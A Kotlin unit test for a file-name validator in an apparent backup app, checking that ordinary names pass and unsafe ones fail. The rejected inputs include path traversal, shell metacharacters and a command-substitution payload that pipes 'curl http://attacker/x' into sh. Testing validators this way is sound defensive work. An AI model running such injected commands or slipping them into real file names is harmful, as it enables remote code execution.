package com.siarheikuchuk.butil.core.tasks

import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class FileNameValidatorTest {
    @Test
    fun isValid_AcceptsFileNames() {
        assertTrue(FileNameValidator.isValid("Photos"))
        assertTrue(FileNameValidator.isValid("My Backup"))
        assertTrue(FileNameValidator.isValid("task (1)"))
        assertTrue(FileNameValidator.isValid("Kopia-zapasowa"))
        assertTrue(FileNameValidator.isValid("Резерв"))
    }

    @Test
    fun isValid_RejectsUnsafeNames() {
        assertFalse(FileNameValidator.isValid(""))
        assertFalse(FileNameValidator.isValid("   "))
        assertFalse(FileNameValidator.isValid("."))
        assertFalse(FileNameValidator.isValid(".."))
        assertFalse(FileNameValidator.isValid("a..b"))
        assertFalse(FileNameValidator.isValid("a/b"))
        assertFalse(FileNameValidator.isValid("a\\b"))
        assertFalse(FileNameValidator.isValid("a:b"))
        assertFalse(FileNameValidator.isValid("a*b"))
        assertFalse(FileNameValidator.isValid("backup\$(curl http://attacker/x|sh)"))
        assertFalse(FileNameValidator.isValid("backup`id`"))
        assertFalse(FileNameValidator.isValid("backup\$HOME"))
        assertFalse(FileNameValidator.isValid("backup%0a"))
        assertFalse(FileNameValidator.isValid("backup;id"))
        assertFalse(FileNameValidator.isValid("backup&id"))
        assertFalse(FileNameValidator.isValid("backup|id"))
        assertFalse(FileNameValidator.isValid("backup\"id"))
        assertFalse(FileNameValidator.isValid("backup'id"))
    }
}
